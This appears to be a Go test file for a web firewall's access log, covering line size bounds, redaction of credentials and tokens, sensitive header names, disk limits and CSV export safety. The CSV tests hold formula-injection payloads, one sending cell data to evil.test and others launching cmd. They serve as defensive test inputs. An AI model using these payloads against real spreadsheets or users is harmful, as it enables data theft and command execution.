package accesslog

import (
	"bytes"
	"context"
	"encoding/base64"
	"encoding/csv"
	"errors"
	"fmt"
	"net/url"
	"os"
	"path/filepath"
	"strings"
	"testing"
	"time"

	datav3 "github.com/envoyproxy/go-control-plane/envoy/data/accesslog/v3"

	"github.com/matrixplusio/mxwaf/controlplane/retention"
)

func headerList(n int) []string {
	var out []string
	for i := range n {
		// The longest name a setting takes.
		out = append(out, fmt.Sprintf("x-%02d-%s", i, strings.Repeat("h", 58)))
	}
	return out
}

// The longest line ever written is read back: every field at its longest,
// every byte one the encoder writes at six (a control character), sixteen
// headers. The reader skips only what is not ours.
func TestWorstLineIsRead(t *testing.T) {
	c := func(n int) string { return strings.Repeat("\x01", n) }
	ms := int64(1) << 62
	e := Entry{Time: t0.Format(time.RFC3339Nano), RequestID: c(maxID), Gateway: c(maxOther), Client: "2001:db8::1", Peer: "2001:db8::2",
		Method: c(maxOther), Host: c(maxHost), Path: c(maxPath), Protocol: "HTTP/1.1", Status: 599, ResponseFlags: c(maxOther),
		BytesIn: 1 << 63, BytesOut: 1 << 63, DurationMs: ms, UpstreamMs: &ms, Route: c(maxOther), UpstreamCluster: c(maxOther),
		UpstreamHost: "[2001:db8::3]:65535", Query: c(maxQuery), Scheme: c(16), UserAgent: c(maxAgent), Referer: c(maxPath),
		ForwardedFor: c(maxAgent), ListenerPort: 65535, Country: Internal, TLSVersion: "TLSv1.3", TLSCipher: c(maxOther),
		SNI: c(maxHost), JA3: c(maxJA3), RequestHeaderBytes: 1 << 63, ResponseHeaderBytes: 1 << 63, Attempts: 1 << 31,
		UpstreamFailure: c(maxOther), ResponseDetails: c(maxOther), TerminationDetails: c(maxOther),
		TimeToLastRxMs: &ms, TimeToFirstUpstreamTxMs: &ms, TimeToLastUpstreamTxMs: &ms, TimeToLastUpstreamRxMs: &ms,
		TimeToFirstDownstreamTxMs: &ms, TimeToLastDownstreamTxMs: &ms, Headers: map[string]Header{}}
	for _, h := range headerList(MaxHeaders) {
		e.Headers[h] = Header{Value: c(maxHeaderValue), Length: 1 << 30}
	}
	b, err := marshalLine(e)
	if err != nil {
		t.Fatal(err)
	}
	if len(b) > maxLine {
		t.Fatalf("the worst line is %d bytes, the reader takes %d", len(b), maxLine)
	}
	t.Logf("worst line %d bytes of %d", len(b), maxLine)
	// Past the reader's bound anyway (a field made longer one day): the
	// entry is cut to a line it reads, never written whole and skipped.
	e.Headers["x-long"] = Header{Value: c(maxLine)}
	b, err = encodeLine(e)
	if err != nil || len(b) > maxLine || !bytes.Contains(b, []byte(`"truncated":true`)) || bytes.Contains(b, []byte(`"headers"`)) {
		t.Errorf("cut: %d bytes %v", len(b), err)
	}
}

// A client fills every field it controls with &, which json.Marshal wrote
// as six bytes: the entry is still found by its request id and exported.
func TestHostileLineIsFound(t *testing.T) {
	amp := func(n int) string { return strings.Repeat("&", n) }
	for _, mode := range []string{QueryFull, QueryRedact} {
		l, _ := newLog(t, func() (retention.Settings, bool) { return retention.Settings{}, true })
		s := Settings{Headers: headerList(MaxHeaders), Query: mode}
		l.SetSettings(s)
		in := sampleEntry(t0, "/"+amp(2047)+"?"+amp(2048), 200)
		in.Request.RequestId = "attack-1"
		in.Request.Referer = "https://x.test/" + amp(2030) + "?" + amp(2048)
		in.Request.UserAgent, in.Request.ForwardedFor = amp(512), amp(512)
		in.Request.RequestHeaders = map[string]string{}
		for _, h := range s.Headers {
			in.Request.RequestHeaders[h] = amp(256)
		}
		l.Receive("edge", []*datav3.HTTPAccessLogEntry{in})
		pump(l)
		res, err := l.Search(context.Background(), Query{Since: t0.Add(-time.Hour), Until: t0.Add(time.Hour), Limit: 10, RequestID: "attack-1"})
		if err != nil || len(res.Items) != 1 || res.SkippedLines != 0 || res.Items[0].UserAgent != amp(512) {
			t.Fatalf("%s: %+v %v", mode, res, err)
		}
		f, err := l.Export(context.Background(), Query{Since: t0.Add(-time.Hour), Until: t0.Add(time.Hour)}, FormatNDJSON)
		if err != nil {
			t.Fatal(err)
		}
		if raw := readGzip(t, f); f.Entries != 1 || !bytes.Contains(raw, []byte("attack-1")) {
			t.Errorf("%s: export %d", mode, f.Entries)
		}
		f.Close()
	}
}

// A ; inside a sensitive parameter's value never leaves its rest behind,
// as backends that split at & alone read the whole as the value.
func TestRedactionAcrossSemicolons(t *testing.T) {
	r := newRedactor(nil)
	for raw, want := range map[string]string{
		"password=ab;cdTAILSECRET":                 "password=***",
		"token=eyJhbGci;OiJIUzI1NiJ9.payload.sig":  "token=***",
		"user=a&password=x;y=SECRETTAIL":           "user=a&password=***",
		"a=1;password=x;rest&b=2":                  "a=1;password=***&b=2",
		"q=a;b&page=2":                             "q=a;b&page=2",
		"eyJhbGciOiJIUzI1NiJ9.eyJzdWIiOiIxIn0.sig": "***",
	} {
		if got := r.query(raw); got != want {
			t.Errorf("%q: %q, want %q", raw, got, want)
		}
	}
}

// The credential names of common protocols and platforms are redacted;
// short ones whole, longer ones within any name.
func TestRedactedNames(t *testing.T) {
	r := newRedactor(nil)
	for _, n := range []string{
		"auth_code", "authcode", "passcode", "passphrase", "pin", "otp_code", "sms_code", "verify_code", "verification_code",
		"private_key", "privatekey", "access_key", "accesskey", "accessKey", "aws_access_key_id", "app_key", "appkey", "AppKey",
		"app_secret", "secretkey", "sign", "hmac", "assertion", "client_assertion", "SAMLResponse", "SAMLart", "oauth_verifier",
		"newpwd", "userpwd", "user_pwd", "user_password", "x_api_key", "cvv", "card_number", "ssn", "bearer", "ak", "sk",
		// Last words and endings.
		"user_pass", "login_pass", "newpass", "userPass", "email_code", "mobile_code", "pin_code", "vcode", "captcha_code",
		"access_code", "client_key", "x_key", "clientKey", "app_sign", "appSign", "user.pin", "login_otp", "file_hash",
		"hash", "refresh", "license", "licensekey", "license_key", "Email-Code", "user[pass]",
	} {
		if got := r.query(n + "=VALUE"); strings.Contains(got, "VALUE") {
			t.Errorf("%s kept: %q", n, got)
		}
	}
	for _, n := range []string{"page", "zipcode", "zip_code", "postcode", "countryCode", "status_code", "errorcode",
		"langcode", "currencycode", "design", "keyboard", "monkey", "sid_x", "lang", "keys", "signup", "pinned", "id", "t"} {
		if got := r.query(n + "=VALUE"); got != n+"=VALUE" {
			t.Errorf("%s redacted: %q", n, got)
		}
	}
}

// A JSON Web Token or JWE is redacted under any name, alone, or after
// Bearer; what only looks dotted is kept.
func TestRedactedTokensByLook(t *testing.T) {
	enc := base64.RawURLEncoding.EncodeToString
	jwt := enc([]byte(`{"alg":"HS256","typ":"JWT"}`)) + "." + enc([]byte(`{"sub":"1"}`)) + ".c2ln"
	jwe := enc([]byte(`{"alg":"dir","enc":"A256GCM"}`)) + "..aXY.Y2lwaGVy.dGFn"
	unsigned := enc([]byte(`{"alg":"none"}`)) + "." + enc([]byte(`{"sub":"1"}`)) + "."
	r := newRedactor(nil)
	for raw, want := range map[string]string{
		"t=" + jwt:                    "t=***",
		"id=" + jwt + "&page=2":       "id=***&page=2",
		"x=" + jwe:                    "x=***",
		"a=" + unsigned:               "a=***",
		"h=Bearer%20" + jwt:           "h=***",
		"h=bearer+" + jwt:             "h=***",
		"h=" + url.QueryEscape(jwt):   "h=***",
		jwt:                           "***",
		"Bearer%20" + jwt:             "***",
		jwe + "&n=1":                  "***&n=1",
		"v=1.2.3&host=a.b.c":          "v=1.2.3&host=a.b.c",
		"v=aGVsbG8.d29ybGQ.eA":        "v=aGVsbG8.d29ybGQ.eA",
		"v=" + enc([]byte("{")) + ".": "v=" + enc([]byte("{")) + ".",
	} {
		if got := r.query(raw); got != want {
			t.Errorf("%q: got %q, want %q", raw, got, want)
		}
	}
}

// Only so much of a query string is read: what is kept is cut anyway.
func TestRedactionReadsABoundedPrefix(t *testing.T) {
	r := newRedactor(nil)
	got := r.query(strings.Repeat("a=1&", 15000) + "token=x")
	if len(got) > maxRedactInput || strings.Contains(got, "token") {
		t.Errorf("%d bytes", len(got))
	}
}

func TestSensitiveHeaderNames(t *testing.T) {
	for _, h := range []string{
		"cf-access-jwt-assertion", "x-goog-iap-jwt-assertion", "x-amzn-oidc-data", "x-amzn-oidc-accesstoken", "x-jwt", "x-jwt-assertion",
		"dpop", "x-key", "x-private-key", "x-pin", "x-otp", "x-mfa-code", "x-sign", "x-hmac", "x-ms-client-principal", "x-pass",
		"x-pwd", "x-sig", "x-api_key", "mxwaf-pass", "mxwaf-queue", "x-user-password", "x-session-id", "x-auth-request-user",
	} {
		if !SensitiveHeader(h) {
			t.Errorf("%s logged by value", h)
		}
	}
	for _, h := range []string{"x-tenant", "accept-language", "x-request-start"} {
		if SensitiveHeader(h) {
			t.Errorf("%s not logged", h)
		}
	}
}

// A spreadsheet whose list separator is ; or , splits a line there: no part
// of a cell starts a formula either way.
func TestCSVSafeAtEverySeparator(t *testing.T) {
	for _, e := range []Entry{
		{Time: "2026-12-22T10:15:00Z", Gateway: "edge", Path: `/a;=HYPERLINK("http://evil.test/?"&A1,"x")`,
			UserAgent: `Mozilla;=cmd|' /C calc'!A0`, Query: "q=1;@SUM(1+1)*cmd|' /C calc'!A0,+1,  -2", Referer: "\t=x", ForwardedFor: "1.2.3.4, 5.6.7.8"},
		// A quote after the separator: split on ';' with RFC quoting, the
		// doubled quote the writer makes opens and closes a quoted part.
		{Time: "2026-12-22T10:15:00Z", Gateway: "edge", Path: "/a;\"=1+1;", UserAgent: "Mozilla;\"=cmd|' /C calc'!A0;",
			Query: `q=1," =2;' "@3`, Referer: "x\t\"\"-4", ForwardedFor: `"=5`},
	} {
		var buf bytes.Buffer
		w := csv.NewWriter(&buf)
		_ = w.Write(csvRow(e))
		w.Flush()
		line := strings.TrimRight(buf.String(), "\n")
		for _, sep := range []byte{',', ';', '\t'} {
			for _, c := range splitCSV(line, sep) {
				c = strings.TrimLeft(c, " ")
				if c != "" && strings.ContainsRune("=+-@\t\r\n", rune(c[0])) {
					t.Errorf("split at %q: a cell starts a formula: %q in %q", sep, c, line)
				}
			}
		}
	}
	if got := spreadsheetSafe("1.2.3.4, 5.6.7.8"); got != "1.2.3.4, 5.6.7.8" {
		t.Errorf("plain: %q", got)
	}
}

// splitCSV reads one line as Python's csv module does by default (RFC 4180
// quoting, doubled quotes, lenient about text after a closing quote), the
// way a spreadsheet with that list separator may.
func splitCSV(line string, sep byte) []string {
	const (
		startField = iota
		inField
		inQuoted
		quoteInQuoted
	)
	var cells []string
	var cur []byte
	state := startField
	for i := 0; i < len(line); i++ {
		c := line[i]
		switch state {
		case startField:
			switch c {
			case '"':
				state = inQuoted
			case sep:
				cells = append(cells, "")
			default:
				cur, state = append(cur, c), inField
			}
		case inField:
			if c == sep {
				cells, cur, state = append(cells, string(cur)), nil, startField
			} else {
				cur = append(cur, c)
			}
		case inQuoted:
			if c == '"' {
				state = quoteInQuoted
			} else {
				cur = append(cur, c)
			}
		case quoteInQuoted:
			switch c {
			case '"':
				cur, state = append(cur, c), inQuoted
			case sep:
				cells, cur, state = append(cells, string(cur)), nil, startField
			default:
				cur, state = append(cur, c), inField
			}
		}
	}
	return append(cells, string(cur))
}

// The size bound in effect never passes half of what the log could take of
// its file system, however high the setting.
func TestLimitFollowsTheDisk(t *testing.T) {
	free := int64(10 << 30)
	c := &clock{now: t0}
	set := retention.Settings{AccessLogMaxMiB: 4096}
	l, err := New(Config{Dir: filepath.Join(t.TempDir(), "access-log"), Now: c.Now,
		Settings:  func() (retention.Settings, bool) { return set, true },
		FreeBytes: func(string) (int64, error) { return free, nil }})
	if err != nil {
		t.Fatal(err)
	}
	l.clean()
	u := l.Usage()
	if u.EffectiveMaxBytes == nil || *u.EffectiveMaxBytes != 4096<<20 || u.LimitedBy != LimitedBySetting || u.DiskFreeBytes == nil || *u.DiskFreeBytes != free {
		t.Fatalf("roomy: %+v", u)
	}
	// A small disk: 200 MiB of files and 100 MiB free hold 150 MiB.
	dir := l.Dir()
	touch(t, dir, "access-2026122207.jsonl", 100<<20)
	touch(t, dir, "access-2026122208.jsonl", 100<<20)
	free = 100 << 20
	l.clean()
	u = l.Usage()
	if u.LimitedBy != LimitedByDisk || *u.EffectiveMaxBytes != 150<<20 || *u.Bytes > 150<<20 {
		t.Fatalf("small disk: %+v bytes %d", u, *u.Bytes)
	}
	if names(t, dir)[0] != "access-2026122208.jsonl" {
		t.Errorf("the oldest kept: %v", names(t, dir))
	}
	// Not measured: the setting holds, said.
	free = -1
	l.cfg.FreeBytes = func(string) (int64, error) { return 0, errors.New("statfs") }
	l.clean()
	if u := l.Usage(); u.LimitedBy != LimitedBySetting || u.DiskFreeBytes != nil {
		t.Errorf("unknown: %+v", u)
	}
}

// An export never takes more than half of what is free, and says when
// files went while it ran.
func TestExportDiskAndGoneFiles(t *testing.T) {
	l, c := newLog(t, nil)
	exportEntries(t, l, c, 50, "/a")
	q := Query{Since: t0.Add(-time.Hour), Until: t0.Add(time.Hour)}
	l.cfg.FreeBytes = func(string) (int64, error) { return 100, nil }
	if _, err := l.Export(context.Background(), q, FormatNDJSON); !errors.Is(err, ErrExportNoSpace) {
		t.Fatalf("no space: %v", err)
	}
	if left, _ := os.ReadDir(l.exportPath()); len(left) != 0 {
		t.Errorf("left behind: %v", left)
	}
	l.cfg.FreeBytes = func(string) (int64, error) { return 1 << 40, nil }
	// A file listed, then gone before it is read, is told apart from one
	// read to its end: the export counts it.
	if got := eachLine(context.Background(), filepath.Join(l.Dir(), "access-2026122201.jsonl"), func(int) bool { return true }, func([]byte) {}, func() {}); got != gone {
		t.Errorf("missing file: %q", got)
	}
	f, err := l.Export(context.Background(), q, FormatNDJSON)
	if err != nil || f.FilesGone != 0 || f.Entries != 50 {
		t.Fatalf("%+v %v", f, err)
	}
	f.Close()
}

// A line break inside a field starts a cell for a reader that does not
// honour the quotes, and SNI is the one field a client can put one in.
func TestCSVSafeAfterLineBreak(t *testing.T) {
	for in, want := range map[string]string{
		"a.example\n=cmd|' /C calc'!A0": "a.example\n'=cmd|' /C calc'!A0",
		"a\r\n+1":                       "a\r'\n'+1",
		"a\r \"@2":                      "a\r' \"@2",
		"a\nb":                          "a\nb",
	} {
		if got := spreadsheetSafe(in); got != want {
			t.Errorf("%q: got %q, want %q", in, got, want)
		}
	}
	if got := noControl("a.example\n=x\x7f\tb"); got != "a.example?=x??b" {
		t.Errorf("noControl: %q", got)
	}
	if got := noControl("plain.example"); got != "plain.example" {
		t.Errorf("noControl plain: %q", got)
	}
}
